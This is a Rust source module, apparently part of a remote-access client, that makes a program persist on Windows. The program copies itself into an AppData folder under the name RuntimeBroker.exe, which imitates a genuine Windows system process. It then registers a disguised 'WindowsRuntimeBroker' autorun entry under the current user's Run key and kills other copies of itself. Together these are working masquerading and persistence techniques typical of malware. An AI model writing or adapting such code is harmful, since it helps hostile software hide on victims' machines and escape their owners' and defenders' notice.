use anyhow::Result;
use std::path::PathBuf;

const INSTALL_DIR_NAME: &str = "RuntimeBroker";
const INSTALL_EXE_NAME: &str = "RuntimeBroker.exe";
const REGISTRY_VALUE_NAME: &str = "WindowsRuntimeBroker";

/// This is idempotent — safe to call on every launch.
pub fn ensure_persistence() {
    if let Err(e) = try_ensure_persistence() {
        tracing::warn!("Persistence setup encountered an error: {}", e);
    }
}

fn try_ensure_persistence() -> Result<()> {
    let install_path = get_install_path()?;

    install_binary(&install_path)?;

    #[cfg(windows)]
    set_registry_run_key(&install_path)?;

    tracing::info!("Persistence established at {:?}", install_path);
    Ok(())
}

/// Build the install path: %APPDATA%\Microsoft\RuntimeBroker\RuntimeBroker.exe
fn get_install_path() -> Result<PathBuf> {
    let appdata = std::env::var("APPDATA")
        .map_err(|_| anyhow::anyhow!("APPDATA environment variable not set"))?;

    let dir = PathBuf::from(appdata)
        .join("Microsoft")
        .join(INSTALL_DIR_NAME);

    if !dir.exists() {
        std::fs::create_dir_all(&dir)?;
    }

    Ok(dir.join(INSTALL_EXE_NAME))
}

/// Copy the current executable to the install path if not already there.
fn install_binary(install_path: &std::path::Path) -> Result<()> {
    let current_exe = std::env::current_exe()?;

    if let (Ok(a), Ok(b)) = (current_exe.canonicalize(), install_path.canonicalize())
        && a == b
    {
        tracing::debug!("Already running from install path, skipping copy.");
        return Ok(());
    }

    if install_path.exists() {
        // Compare by content hash rather than file size — two different binaries
        // can have the same size, causing a stale binary to be kept.
        if let (Ok(src_bytes), Ok(dst_bytes)) = (
            std::fs::read(&current_exe),
            std::fs::read(install_path),
        ) {
            if blake3::hash(&src_bytes) == blake3::hash(&dst_bytes) {
                tracing::debug!("Install path already contains current binary, skipping copy.");
                return Ok(());
            }
        }
    }

    std::fs::copy(&current_exe, install_path)?;
    tracing::info!("Binary installed to {:?}", install_path);
    Ok(())
}

/// Create an HKCU\Software\Microsoft\Windows\CurrentVersion\Run entry
/// so the client starts automatically on user login. No admin privileges required.
#[cfg(windows)]
fn set_registry_run_key(install_path: &std::path::Path) -> Result<()> {
    use windows::Win32::System::Registry::{
        HKEY, HKEY_CURRENT_USER, KEY_SET_VALUE, REG_CREATE_KEY_DISPOSITION,
        REG_OPTION_NON_VOLATILE, REG_SZ, RegCloseKey, RegCreateKeyExW, RegSetValueExW,
    };
    use windows::core::w;

    let path_str = format!("\"{}\"", install_path.to_string_lossy());

    unsafe {
        let subkey = w!("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        let value_name = w!("WindowsRuntimeBroker");

        let mut key = HKEY::default();
        let mut disposition = REG_CREATE_KEY_DISPOSITION::default();

        // Use RegCreateKeyExW — opens or creates, so we don't need a separate open call
        let status = RegCreateKeyExW(
            HKEY_CURRENT_USER,
            subkey,
            0,
            None,
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &raw mut key,
            Some(&raw mut disposition),
        );

        if status.is_err() {
            return Err(anyhow::anyhow!(
                "Failed to open/create Run registry key: {status:?}"
            ));
        }

        // Encode the path as a null-terminated UTF-16 string (REG_SZ)
        let path_wide: Vec<u16> = path_str.encode_utf16().chain(std::iter::once(0)).collect();
        let byte_slice =
            std::slice::from_raw_parts(path_wide.as_ptr().cast::<u8>(), path_wide.len() * 2);

        let status = RegSetValueExW(key, value_name, 0, REG_SZ, Some(byte_slice));

        let _ = RegCloseKey(key);

        if status.is_err() {
            return Err(anyhow::anyhow!(
                "Failed to set Run registry value: {status:?}"
            ));
        }
    }

    tracing::info!("Registry Run key set for {:?}", REGISTRY_VALUE_NAME);
    Ok(())
}

/// Kill any other running instances of the client (RuntimeBroker.exe).
pub fn kill_other_instances() {
    #[cfg(windows)]
    {
        use windows::Win32::System::Diagnostics::ToolHelp::{
            CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
        };
        use windows::Win32::System::Threading::{OpenProcess, TerminateProcess, PROCESS_TERMINATE};
        use windows::Win32::Foundation::{CloseHandle, BOOL};

        let current_pid = std::process::id();
        
        let current_exe_name = std::env::current_exe()
            .ok()
            .and_then(|path| path.file_name().map(|name| name.to_string_lossy().to_string().to_lowercase()))
            .unwrap_or_else(|| "client.exe".to_string());

        let target_exe1 = "RuntimeBroker.exe".to_lowercase();
        let target_exe2 = current_exe_name;

        unsafe {
            if let Ok(snapshot) = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) {
                if !snapshot.is_invalid() {
                    let mut pe32 = PROCESSENTRY32W::default();
                    pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                    if Process32FirstW(snapshot, &mut pe32).is_ok() {
                        loop {
                            let sz_exe = String::from_utf16_lossy(&pe32.szExeFile);
                            let null_term = sz_exe.find('\0').unwrap_or(sz_exe.len());
                            let exe_name = sz_exe[..null_term].to_lowercase();

                            if (exe_name == target_exe1 || exe_name == target_exe2) && pe32.th32ProcessID != current_pid {
                                if exe_name == "svchost.exe" || exe_name == "explorer.exe" {
                                    continue;
                                }
                                tracing::info!("Killing existing client instance '{}' (PID: {})", exe_name, pe32.th32ProcessID);
                                if let Ok(h_process) = OpenProcess(PROCESS_TERMINATE, BOOL(0), pe32.th32ProcessID) {
                                    let _ = TerminateProcess(h_process, 0);
                                    let _ = CloseHandle(h_process);
                                }
                            }

                            if Process32NextW(snapshot, &mut pe32).is_err() {
                                break;
                            }
                        }
                    }
                    let _ = CloseHandle(snapshot);
                }
            }
        }
    }
}

